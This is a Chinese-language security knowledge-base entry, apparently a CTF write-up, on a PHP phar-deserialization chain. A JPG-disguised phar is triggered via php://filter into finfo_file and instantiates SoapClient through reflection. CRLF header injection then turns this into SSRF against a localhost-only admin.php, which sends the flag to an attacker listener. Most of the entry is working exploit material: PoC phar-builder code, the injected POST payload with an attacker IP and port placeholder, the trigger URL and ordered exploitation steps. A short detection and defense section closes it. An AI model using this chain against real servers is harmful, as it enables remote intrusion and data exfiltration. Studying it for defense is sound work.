---
id: web-php-deserialization-phar-wakeup-reflection-soapclient-crlf-ssrf-admin-chain
title: 上传 phar 图片经 finfo_file 触发反序列化：__wakeup 反射 newInstanceArgs 实例化 SoapClient，CRLF 头 SSRF 本机 admin.php 后靠 __destruct 回传 flag
type: scenario
domain: web
path: web/php/deserialization
technique: phar-fininfo-reflection-soapclient-crlf-ssrf-admin-chain
tags:
- php
- deserialization
- phar
- php-filter
- fileinfo
- soapclient
- crlf
- ssrf
- reflection
- file-upload
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:52:01+08:00'
  notes: 已对照原文与图 19-22 及回连截图核对：index.php 上传限制、func.php 正则、class.php __wakeup 反射、admin.php Ad 类、phar stub 与 php filter resource phar 触发串、SoapClient CRLF 载荷均与原源码一致；无 sources 字段；未实机复现。
url: /docs/web/php/deserialization/web-php-deserialization-phar-wakeup-reflection-soapclient-crlf-ssrf-admin-chain/
draft: false
kb_aliases:
- php filter resource phar 绕黑名单
- ReflectionClass newInstanceArgs SoapClient
- phar stub script language php 绕 <? 过滤
- SoapClient CRLF 打本机 admin.php
- finfo_file 触发 phar 反序列化
- 反序列化反射三段调用
---

## 一句话结论

上传点只做后缀/`$_FILES['type']`/内容含 `<?` 检查、存储后由另一个接口把用户给的 URL 交给 `finfo_file()` 时：把 metadata 为 `File` 对象的 phar 用 `<script language="php">__HALT_COMPILER();</script>` 作 stub（不含 `<?`）改名 `.jpg` 上传；再走 `url=php://filter/resource=phar://...`（黑名单只锚定开头 scheme 且禁 `file|data|..`，此串前缀是 `php`）让 `finfo_file` 打开 phar → 触发 `File::__wakeup()` → `ReflectionClass($this->func)->newInstanceArgs($this->file_name)` 实例化 `SoapClient(null, ['location'=>..., 'user_agent'=>含 CRLF、uri=>...])` → `$a->check()` 触发 `SoapClient::__call` 发 SOAP 请求；`user_agent` 的 CRLF 注入 `Content-Type`/`Content-Length`/body，SSRF 到仅允许 127.0.0.1 的 `admin.php`，其 `Ad::__destruct` 把 flag 回传给攻击者监听端口。

## 原理

- **触发点 finfo_file + phar**：`File::getMIME()` 里 `finfo_file($finfo, $this->file_name)` 最终走 `php_stream_open_wrapper_ex`，`php://filter/resource=phar://...` 的外层 filter wrapper 去掉自己前缀后把 resource 交给 phar wrapper，解析 PHAR manifest 并对 metadata 执行 `php_var_unserialize()`（PHP < 8.0 自动）。`__HALT_COMPILER();` 之前的 stub 写成 `<script language="php">...</script>`：PHP 5 长标签语法、且内容不含 `<?`，可过 `mb_strpos($data,"<?")` 这类内容过滤，同时仍是合法 phar stub。
- **黑名单绕过**：`url` 正则 `/^(ftp|zlib|data|glob|phar|ssh2|...)(.|\s)*|(.|\s)*(file|data|\.\.)(.|\s)*/i` 第一段锚定开头、第二段禁任意位置的 `file`/`data`/`..`；`php://filter/resource=phar://...` 开头是 `php`、且 `filter` 不含 `file` 子串、无 `data`/`..`，整串不命中。
- **反射实例化任意类**：`File::__wakeup()` 逻辑为 `$class = new ReflectionClass($this->func); $a = $class->newInstanceArgs($this->file_name); $a->check();`——`func` 和 `file_name` 完全来自反序列化对象，任意类可用数组参数构造，且随后会调用攻击者指定的方法名 `check()`。
- **用 SoapClient 做 SSRF**：`func=SoapClient`、`file_name=[null, ['location'=>'http://127.0.0.1/admin.php','user_agent'=>..., 'uri'=>'hello']]` 时 `newInstanceArgs` 相当于 `new SoapClient(null, $options)`；`$a->check()` 调不存在的方法 → `SoapClient::__call` 拼一个 SOAP HTTP 请求发往 `location`。`user_agent` 里放 `\r\n` 可注入 `Content-Type: application/x-www-form-urlencoded`、`Content-Length` 和任意 POST body（SOAP 默认 XML 头被注入的同名头覆盖/绕过）。
- **打本机 admin.php**：`admin.php` 只在 `$_SERVER['REMOTE_ADDR']=='127.0.0.1'` 时处理 `$_POST['admin']` 的 `ip/port/clazz/func1..3/arg1..3`，构造 `Ad` 对象：`check()` 用 `ReflectionClass($this->clazz)->newInstanceArgs()` + 3 次 `ReflectionMethod(...,funcN)->invoke($instance, argN)`（用 `SplStack` + 3 次 `push` 即可空转通过），脚本结束时 `Ad::__destruct()` 调 `getFlag($ip,$port)` 把 flag 发给攻击者。
- **为什么能连环**：反序列化 gadget 不需要“危险函数”，全靠“反射实例化 + 已存在类的魔术方法（`__wakeup/__toString/__destruct/__call`）”把数据推向本机另一个只认来源 IP 的接口；来源 IP 校验被 SSRF 的 127.0.0.1 天然满足。

## 触发条件

- 存在上传点可落盘任意内容（jpg/png 后缀 + 仅内容不含 `<?` 的检查），且返回/可预测存储路径（`upload/<md5(ip)>/<md5(filename)>.<ext>`）。
- 另一接口把用户可控 URL 交给 `finfo_file`/`file_get_contents` 等会打开 phar 的函数，且过滤只拦 `phar`/`file` 等前缀或子串、未禁 `php://filter`。
- PHP < 8.0（phar metadata 自动反序列化）；存在 `ReflectionClass::newInstanceArgs` 的 `__wakeup` 型 gadget 类（或同形反射 gadget）。
- 内网/本机有仅限 127.0.0.1 的管理接口（`admin.php`）可被 SSRF 命中，且它会把结果外带。

## 利用步骤

1. 生成 phar：stub 用 `<script language="php">__HALT_COMPILER();</script>`；metadata 放 `File{file_name=[null, ['location'=>'http://127.0.0.1/admin.php','user_agent'=>"xxxxx\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: N\r\n\r\nadmin=&ip=<attacker>&port=<port>&clazz=SplStack&func1=push&func2=push&func3=push&arg1=123456&arg2=123456&arg3=123456",'uri'=>'hello']], func='SoapClient'}`。
2. 把 `test.phar` 改名 `test.jpg`，POST 上传（`type=image/jpeg`、jpg 后缀、内容无 `<?` 均通过）。
3. 向 `func.php` 提交 `submit=1&url=php://filter/resource=phar://upload/<md5(你的IP)>/<md5("test.jpg")>.jpg`。
4. `finfo_file` 触发 phar 反序列化 → 反射实例化 SoapClient → CRLF 注入 SSRF 到 127.0.0.1/admin.php → `Ad::__destruct` 调 `getFlag` 回连你的监听端口（如 `nc -lvnp 2334`）拿到 flag。

## PoC

生成 phar（要点）：

```php
<?php
$phar = new Phar('test.phar');
$phar->startBuffering();
$phar->addFromString('test.txt','text');
$phar->setStub('<script language="php">__HALT_COMPILER();</script>');

class File {
    public $file_name = "";
    public $func = "SoapClient";
    function __construct(){
        $target = "http://127.0.0.1/admin.php";
        $post_string = 'admin=&ip=<attacker-ip>&port=<port>&clazz=SplStack&func1=push&func2=push&func3=push&arg1=123456&arg2=123456&arg3=123456' . "\r\n";
        $this->file_name = [
            null,
            array('location' => $target,
                  'user_agent'=> "xxxxx\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ".strlen($post_string)."\r\n\r\n".$post_string,
                  'uri'=>'hello')
        ];
    }
}
$phar->setMetadata(new File);
$phar->stopBuffering();
```

触发 URL：

```
php://filter/resource=phar://upload/2bc454e1fc8129de63d3c034e5c0c24f/0412c29576c708cf0155e8de242169b1.jpg
```

## 变体与关联

- phar 前缀/黑名单绕过通用原语：[[web-php-deserialization-phar-prefix-wrapper-bypass]]；finfo 触发面：[[web-php-deserialization-finfo-file-buffer-mime-content-type-phar-trigger]]。
- SoapClient CRLF SSRF 原语：[[web-php-native-class-soapclient-call-ssrf-crlf]]。
- 同形“反射三段调用 gadget”（clazz/func1-3/arg1-3）见 [[web-php-deserialization-reflection-three-slot-mysqli-rogue-mysql-phar]]。
- `<?` 内容过滤用 PHP 长标签/替代写法绕过的通用手法：[[web-generic-file-upload-script-language-php-longtag-content-filter-bypass]]。

## 检测与防御

- 检测：上传 jar/zip/phar 特征（`__HALT_COMPILER`、Phar 魔数）与 `script language=php` 长标签；`url` 参数出现嵌套 `php://filter/resource=`、二次 scheme；`SoapClient` 反序列化/`ReflectionClass::newInstanceArgs` 出现在 `__wakeup`；本机 127.0.0.1 对 admin 接口的异常 POST（带 `application/x-www-form-urlencoded` body 的 SOAP 请求）。
- 防御：禁用 phar（或升级 PHP 8）；URL 校验同时禁 `php://filter` 与嵌套 scheme，改用白名单 + 解析后 host 校验；对 `admin.php` 的本机限制改为 token/签名而非仅 IP；gadget 类去掉 `ReflectionClass` 调用与 `__wakeup`；上传内容按目标编码解码后过滤并重命名/去脚本。
